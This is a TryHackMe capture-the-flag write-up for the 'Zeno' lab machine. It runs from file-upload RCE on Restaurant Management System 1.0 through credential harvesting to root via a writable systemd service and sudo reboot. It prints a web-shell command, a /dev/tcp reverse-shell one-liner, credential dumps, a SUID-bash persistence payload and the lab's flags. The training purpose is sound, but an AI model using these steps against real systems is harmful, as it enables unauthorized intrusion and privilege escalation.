# TryHackMe — Zeno

> **Platform:** TryHackMe  
> **Difficulty:** Medium  
> **Category:** Linux, Web Exploitation, Privilege Escalation  
> **Tags:** `RCE` `File Upload` `LinPEAS` `Sudo Abuse` `Systemd Service Hijack`

---

## Summary

Zeno hosts a Restaurant Management System (RMS) on a non-standard port, vulnerable to an unauthenticated remote code execution via malicious file upload (EDB-47520). Initial access is gained as `apache`, followed by credential harvesting through LinPEAS — exposing a cleartext password in `/etc/fstab` that belongs to the local user `edward`. Privilege escalation is achieved by abusing `sudo reboot` rights alongside a world-writable systemd service file, which gets executed as `root` on the next boot.

---

## Enumeration

### Nmap

```
Open 10.49.149.201:22   — SSH
Open 10.49.149.201:12340 — HTTP
```

### Port 12340 — HTTP

The web service is **Pathfinder Hotel Restaurant**, running **Restaurant Management System 1.0**.

A public exploit exists for unauthenticated RCE via file upload:  
🔗 [EDB-47520 — RMS 1.0 Remote Code Execution](https://www.exploit-db.com/exploits/47520)

---

## Initial Foothold

### RCE via File Upload

Modify the exploit script to target the correct URL, then run:

```bash
python3 rms-rce.py http://10.49.149.201:12340
```

The shell gets uploaded to:

```
http://10.49.149.201:12340/rms/images/reverse-shell.php
```

Verify code execution:

```bash
curl 'http://10.49.149.201:12340/rms/images/reverse-shell.php?cmd=id'
# uid=48(apache) gid=48(apache) groups=48(apache)
```

### Reverse Shell

```bash
# Trigger the shell
curl --get \
  --data-urlencode 'cmd=sh -i >& /dev/tcp/<LHOST>/4444 0>&1' \
  'http://10.49.149.201:12340/rms/images/reverse-shell.php'

# Catch it
nc -lvnp 4444
```

### Shell Stabilisation

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z
stty raw -echo; fg
```

---

## Post-Exploitation — Internal Enumeration

Running LinPEAS reveals several interesting findings.

### Sudo Version

```
Sudo version 1.8.23
```

### Credentials in PHP Config Files

```
/var/www/html/rms/connection/config.php
  DB_DATABASE = dbrms
  DB_USER     = root
  DB_PASSWORD = veerUffIrangUfcubyig
```

### MySQL — Credential Dump

```bash
mysql -u root -p
# password: veerUffIrangUfcubyig
```

```sql
USE dbrms;
SELECT * FROM members;
```

| Email | Hash | Cracked |
|---|---|---|
| omolewastephen@gmail.com | `81dc9bdb...` | `1234` |
| jsmith@sample.com | `1254737c...` | `jsmith123` |
| edward@zeno.com | `6f72ea07...` | ❌ not cracked |

### Credentials in `/etc/fstab`

```
//10.10.10.10/secret-share  /mnt/secret-share  cifs
  username=zeno
  password=FrobjoodAdkoonceanJa
```

> The `fstab` password belongs to the local user `edward`.

```
edward : FrobjoodAdkoonceanJa
```

---

## Lateral Movement — SSH as edward

```bash
ssh edward@10.49.149.201
```

### User Flag

```
THM{070cab2c9dc622e5d25c0709f6cb0510}
```

---

## Privilege Escalation

### Sudo Rights

```bash
sudo -l
# (ALL) NOPASSWD: /usr/sbin/reboot
```

Edward can reboot as root with no password. The attack path: locate a world-writable `.service` file, inject a malicious `ExecStart`, then trigger the reboot so `systemd` runs the payload as `root`.

Reference: [Sudo Reboot — Linux Privilege Escalation](https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/sudo-reboot-privilege-escalation)

### Find Writable Service Files

```bash
find / -writable -name "*.service" 2>/dev/null
# /etc/systemd/system/zeno-monitoring.service
```

### Inject SUID Payload

Edit `/etc/systemd/system/zeno-monitoring.service`:

```ini
[Unit]
Description=Zeno monitoring

[Service]
Type=simple
User=root
ExecStart=/usr/bin/chmod +s /bin/bash

[Install]
WantedBy=multi-user.target
```

### Trigger Reboot

```bash
sudo /usr/sbin/reboot
```

Wait ~2 minutes for the machine to come back up, then SSH back in as `edward`.

### Spawn Root Shell

```bash
ls -la /bin/bash   # confirm: -rwsr-sr-x (SUID set)
/bin/bash -p

id
# uid=1000(edward) euid=0(root) egid=0(root)
```

### Root Flag

```
THM{b187ce4b85232599ca72708ebde71791}
```

---

## Attack Chain

```
Port 12340 (RMS 1.0)
    │
    ▼
RCE via File Upload (EDB-47520)
    │
    ▼
Shell as apache
    │
    ▼
LinPEAS → /etc/fstab cleartext creds
    │
    ▼
SSH as edward (lateral movement)
    │
    ▼
sudo reboot + writable zeno-monitoring.service
    │
    ▼
SUID /bin/bash → root shell
```

---

## Key Takeaways

- **RMS 1.0** has a well-known public exploit — always check service versions during enumeration.
- **Cleartext credentials in `/etc/fstab`** are an easy win during post-exploitation, often overlooked.
- **Sudo reboot** is not obviously dangerous, but combined with a writable systemd service file it becomes a clean privesc path.
- When brute-forcing hashes fails, look sideways — credentials are often reused across configs.